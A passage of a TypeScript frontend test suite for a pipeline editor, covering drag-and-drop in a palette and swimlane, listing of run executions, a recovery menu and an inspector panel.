    await w.find('input').setValue('zzz')
    expect(w.find('.pp-empty').text()).toContain('zzz')
  })

  it('carries the item as drag data', async () => {
    const w = mount(PipelinePalette, { props: { roles }, global: { plugins: [i18n] } })
    const data = new Map<string, string>()
    await w.find('.pp-item').trigger('dragstart', { dataTransfer: { setData: (k: string, v: string) => data.set(k, v), effectAllowed: '' } })
    expect(JSON.parse(data.get(DND_PALETTE)!)).toMatchObject({ kind: 'role', roleKey: 'dev' })
  })
})

describe('PipelineSwimlane', () => {
  it('emits a palette drop into a column as "into" and onto a gutter as a new layer', async () => {
    const graph = seedGraph()
    const w = mount(PipelineSwimlane, {
      props: { graph, stages: [], roleLabels: {}, agentLabels: {}, runNodes: {}, badges: laneBadges(graph), now: 0, selectedId: null, locked: false, canReorder: false },
      global: { plugins: [i18n] },
    })
    const item = JSON.stringify({ kind: 'gate', label: 'Gate', description: '' })
    const dt = { types: [DND_PALETTE], getData: (k: string) => (k === DND_PALETTE ? item : ''), dropEffect: '' }
    await w.findAll('.lane')[1].trigger('drop', { dataTransfer: dt })
    await w.findAll('.lane-gutter')[2].trigger('drop', { dataTransfer: dt })
    expect(w.emitted('drop-item')?.map((e) => e[1])).toEqual([{ mode: 'into', layer: 1 }, { mode: 'newLayer', layer: 2 }])
  })

  it('moves a card to the next layer with Alt+→', async () => {
    const graph = seedGraph()
    const w = mount(PipelineSwimlane, {
      props: { graph, stages: [], roleLabels: {}, agentLabels: {}, runNodes: {}, badges: new Map(), now: 0, selectedId: null, locked: false, canReorder: false },
      global: { plugins: [i18n] },
    })
    await w.find('.lane-card[data-node-id="plan"]').trigger('keydown', { key: 'ArrowRight', altKey: true })
    expect(w.emitted('move-node')?.[0]).toEqual(['plan', { mode: 'into', layer: 1 }])
  })
})

describe('PipelineExecutions', () => {
  it('lists only this pipeline\'s runs, newest first, and counts the unattributed ones', async () => {
    tokens = {
      workspace_path: '/ws',
      workspace: {
        current_run: null,
        runs: [
          { run_id: 'a', task: 'first', pipeline_id: 'p1', outcome: 'completed', started_at: '2026-10-06T01:00:00Z', ended_at: '2026-10-06T01:10:00Z' },
          { run_id: 'b', task: 'other pipeline', pipeline_id: 'p2', outcome: 'completed' },
          { run_id: 'c', task: 'second', pipeline_id: 'p1', outcome: 'aborted', started_at: '2026-10-07T01:00:00Z', ended_at: '2026-10-07T01:05:00Z', node_states: { plan: { status: 'done' } } },
          { run_id: 'd', task: 'legacy' },
        ],
      },
    }
    const server = graphServer()
    const scope = effectScope()
    const w = scope.run(() => mount(PipelineExecutions, {
      props: { backend: server.mock.backend, workspacePath: '/ws', pipelineId: 'p1', graph: seedGraph(), run: EMPTY_RUN, roleLabels: {}, agentLabels: {}, now: Date.now() },
      global: { plugins: [i18n], stubs: { teleport: true, PipelineCanvas: { props: ['runNodes'], template: '<div class="canvas-stub">{{ JSON.stringify(runNodes) }}</div>' } } },
    }))!
    await flushPromises()
    const runs = w.findAll('.px-run')
    expect(runs.map((r) => r.find('.px-run-task').text())).toEqual(['second', 'first'])
    expect(w.find('.px-head').text()).toContain('second')
    expect(w.find('.canvas-stub').text()).toContain('"plan"')
    expect(w.text()).toContain('1 older run')
    scope.stop()
  })

  function mountExec(run: RunSnapshot) {
    const server = graphServer()
    const scope = effectScope()
    const w = scope.run(() => mount(PipelineExecutions, {
      props: { backend: server.mock.backend, workspacePath: '/ws', pipelineId: 'p1', graph: seedGraph(), run, roleLabels: {}, agentLabels: {}, now: Date.now() },
      global: { plugins: [i18n], stubs: { teleport: true, PipelineCanvas: { template: '<div class="canvas-stub" />' } } },
    }))!
    return { w, scope }
  }

  it('disables Next like the sidebar: while a gate waits and on the last stage, saying why', async () => {
    tokens = { workspace_path: '/ws', workspace: { current_run: null, runs: [] } }
    const live: RunSnapshot = { pipelineId: 'p1', state: 'running', gate: null, nodes: {} }
    const cases: Array<[RunSnapshot, string | undefined]> = [
      [{ ...live, gate: 'gate' }, 'pipelineEditor.controlPane.next-gated'],
      [{ ...live, lastStage: true }, 'pipelineEditor.controlPane.last-stage'],
      [live, undefined],
    ]
    for (const [run, key] of cases) {
      const { w, scope } = mountExec(run)
      await flushPromises()
      const next = w.get('[data-test="exec-next"]')
      if (key) {
        expect(next.attributes('disabled')).toBeDefined()
        expect(next.attributes('title')).toBe(i18n.global.t(key))
      } else {
        expect(next.attributes('disabled')).toBeUndefined()
        await next.trigger('click')
        expect(w.emitted('control')).toEqual([['next']])
      }
      scope.stop()
    }
  })

  it('renders a tokens.notice refetch exactly as it rendered the tokens.changed snapshot', async () => {
    const snap = {
      workspace_path: '/ws',
      workspace: {
        current_run: { run_id: 'live', task: 'now', pipeline_id: 'p1', started_at: '2026-10-08T01:00:00Z', ended_at: null },
        runs: [
          { run_id: 'a', task: 'first', pipeline_id: 'p1', outcome: 'completed', started_at: '2026-10-06T01:00:00Z', ended_at: '2026-10-06T01:10:00Z', totals: { input: 5, output: 7 } },
          { run_id: 'c', task: 'second', pipeline_id: 'p1', outcome: 'aborted', node_states: { plan: { status: 'done' } } },
          { run_id: 'd', task: 'legacy' },
        ],
      },
    }
    const empty = { workspace_path: '/ws', workspace: { current_run: null, runs: [] } }
    const live: RunSnapshot = { pipelineId: 'p1', state: 'running', gate: null, nodes: {} }

    const server = graphServer()
    const scope = effectScope()
    const mountWith = () => scope.run(() => mount(PipelineExecutions, {
      props: { backend: server.mock.backend, workspacePath: '/ws', pipelineId: 'p1', graph: seedGraph(), run: live, roleLabels: {}, agentLabels: {}, now: 0 },
      global: { plugins: [i18n], stubs: { teleport: true, PipelineCanvas: { props: ['runNodes'], template: '<div class="canvas-stub">{{ JSON.stringify(runNodes) }}</div>' } } },
    }))!
    // Old path: the event carries the snapshot.
    tokens = empty
    const viaEvent = mountWith()
    await flushPromises()
    server.mock.emit('tokens.changed', snap)
    await flushPromises()
    const expected = viaEvent.html()
    viaEvent.unmount()

    tokens = empty
    const viaNotice = mountWith()
    await flushPromises()
    expect(server.mock.tokenWatches).toContain('/ws')
    tokens = snap
    const before = server.mock.sent.filter((s) => s.type === 'tokens.snapshot').length
    server.mock.emit('tokens.notice', { workspace_path: '/other', version: 1 })
    server.mock.emit('tokens.notice', { workspace_path: '/ws', version: 2 })
    server.mock.emit('tokens.notice', { workspace_path: '/ws', version: 3 })
    await new Promise((resolve) => setTimeout(resolve, 10))
    await flushPromises()
    const refetches = server.mock.sent.filter((s) => s.type === 'tokens.snapshot').slice(before)
    expect(refetches).toEqual([{ type: 'tokens.snapshot', payload: { workspace_path: '/ws' }, timeoutMs: undefined }])
    expect(viaNotice.html()).toBe(expected)
    viaNotice.unmount()
    expect(server.mock.tokenWatches).not.toContain('/ws')
    scope.stop()
  })

  it('says in the header which step failed and why', async () => {
    tokens = {
      workspace_path: '/ws',
      workspace: {
        current_run: null,
        runs: [{ run_id: 'a', task: 'ship', pipeline_id: 'p1', outcome: 'failed', node_states: { plan: { status: 'done' }, fe: { status: 'failed', error: 'kickoff never reached the agent' } } }],
      },
    }
    const { w, scope } = mountExec(EMPTY_RUN)
    await flushPromises()
    const why = w.get('[data-test="run-error"]')
    expect(why.text()).toBe(i18n.global.t('pipelineEditor.exec.failed-step', { name: 'Frontend', error: 'kickoff never reached the agent' }))
    scope.stop()
  })
})

describe('PipelineExecutions recovery (D4)', () => {
  function mountExec(run: RunSnapshot) {
    const server = graphServer()
    const scope = effectScope()
    const w = scope.run(() => mount(PipelineExecutions, {
      props: { backend: server.mock.backend, workspacePath: '/ws', pipelineId: 'p1', graph: seedGraph(), run, roleLabels: {}, agentLabels: {}, now: Date.now() },
      global: { plugins: [i18n], stubs: { teleport: true, PipelineCanvas: { template: '<div class="canvas-stub" />' } } },
    }))!
    return { w, scope }
  }
  const stopped: RunSnapshot = { pipelineId: 'p1', state: 'aborted', gate: null, nodes: {} }
  const twoRuns = {
    workspace_path: '/ws',
    workspace: {
      current_run: null,
      runs: [
        { run_id: 'a', task: 'first', pipeline_id: 'p1', outcome: 'completed', started_at: '2026-10-28T01:00:00Z', ended_at: '2026-10-28T01:10:00Z' },
        { run_id: 'b', task: 'second', pipeline_id: 'p1', outcome: 'aborted', started_at: '2026-10-29T01:00:00Z', ended_at: '2026-10-29T01:10:00Z' },
      ],
    },
  }

  it('offers Resume, Start Over and Reset in one Recover menu, each saying what it does', async () => {
    tokens = twoRuns
    const { w, scope } = mountExec(stopped)
    await flushPromises()
    const bar = w.get('.px-bar')
    expect(bar.findAll('button').map((b) => b.text())).toEqual([i18n.global.t('pipelineEditor.recover.title')])
    await w.get('.px-bar .pam-trigger').trigger('click')
    const items = w.findAll('.pam-list [role="menuitem"]')
    expect(items.map((b) => b.attributes('data-action'))).toEqual(['resume', 'restart', 'reset'])
    expect(items.map((b) => b.find('.pam-desc').text())).toEqual([
      i18n.global.t('pipelineEditor.recover.resume-desc'),
      i18n.global.t('pipelineEditor.recover.restart-desc'),
      i18n.global.t('pipelineEditor.recover.reset-desc'),
    ])
    await w.get('.pam-list [data-action="restart"]').trigger('click')
    expect(w.emitted('control')).toEqual([['restart']])
    scope.stop()
  })

  it('turns recovery off while an earlier run is on screen, saying it acts on the latest run', async () => {
    tokens = twoRuns
    const { w, scope } = mountExec(stopped)
    await flushPromises()
    expect(w.find('.px-older').exists()).toBe(false)
    await w.findAll('.px-run')[1].trigger('click') // "first", the older one
    expect(w.get('.px-head').text()).toContain('first')
    expect(w.get('.px-bar .pam-trigger').attributes('disabled')).toBeDefined()
    expect(w.get('.px-older').text()).toContain(i18n.global.t('pipelineEditor.recover.older-run'))
    await w.get('.px-older button').trigger('click')
    expect(w.get('.px-head').text()).toContain('second')
    expect(w.get('.px-bar .pam-trigger').attributes('disabled')).toBeUndefined()
    scope.stop()
  })
})

describe('PipelineInspector header', () => {
  it('carries the card\'s glyph and run status, so the panel reads as that node', () => {
    const mock = createMockBackend('connected')
    const run: RunSnapshot = { pipelineId: 'p1', state: 'running', gate: null, nodes: { fe: { status: 'running' } } }
    const w = mount(PipelineInspector, {
      props: { backend: mock.backend, graph: seedGraph(), node: slot('fe', 'Frontend'), stage: null, roles, agentOptions: [], run, now: Date.now(), locked: true, workspacePath: '/ws' },
      global: { plugins: [i18n] },
    })
    expect(w.find('.pi-glyph').text()).toBe('D') // Developer
    expect(w.find('.pi-status').text()).toContain('Running')
  })
})

describe('PipelineSwimlane overflow cue', () => {
  it('says how many layers are off to the right and scrolls to them', async () => {
    const graph = seedGraph()
    const w = mount(PipelineSwimlane, {
      props: { graph, stages: [], roleLabels: {}, agentLabels: {}, runNodes: {}, badges: new Map(), now: 0, selectedId: null, locked: false, canReorder: false },
      global: { plugins: [i18n] }, attachTo: document.body,
    })
    const scroller = w.find('.lane-scroll').element as HTMLElement
    Object.defineProperty(scroller, 'clientWidth', { configurable: true, value: 600 })
    Object.defineProperty(scroller, 'scrollWidth', { configurable: true, value: 1500 })
    const lanes = w.findAll('.lane').map((l) => l.element as HTMLElement)
    lanes.forEach((el, i) => { Object.defineProperty(el, 'offsetLeft', { configurable: true, value: 200 + i * 290 }) })
    let scrolledTo = -1
    scroller.scrollTo = ((opts: ScrollToOptions) => { scrolledTo = Number(opts.left) }) as typeof scroller.scrollTo
    await w.find('.lane-scroll').trigger('scroll')
    await flushPromises()
    const more = w.find('.lane-more')
    expect(more.text()).toContain('2 more layers') // layers starting past 600px: 3rd (780) and 4th (1070)
    await more.trigger('click')
    expect(scrolledTo).toBeGreaterThan(0)
    w.unmount()
  })
})

describe('PipelineInspector inputs', () => {
  it('shows each upstream as its card and hands its output to the prompt', async () => {
    const mock = createMockBackend('connected')
    const w = mount(PipelineInspector, {
      props: { backend: mock.backend, graph: seedGraph(), node: slot('fe', 'Frontend'), stage: null, roles, agentOptions: [], run: EMPTY_RUN, now: Date.now(), locked: false, workspacePath: '/ws' },
      global: { plugins: [i18n] }, attachTo: document.body,
    })
    expect(w.find('.pi-input .pi-input-glyph').text()).toBe('P') // Planner
    await w.find('.pi-handoff-chip').trigger('click')
    const [, ops] = (w.emitted('edit') as [string, GraphOp[]][])[0]
    expect(ops[0]).toMatchObject({ op: 'update_node', id: 'fe', slot: { kickoffBody: expect.stringContaining('{{prev.summary}}') } })
    w.unmount()
  })
})
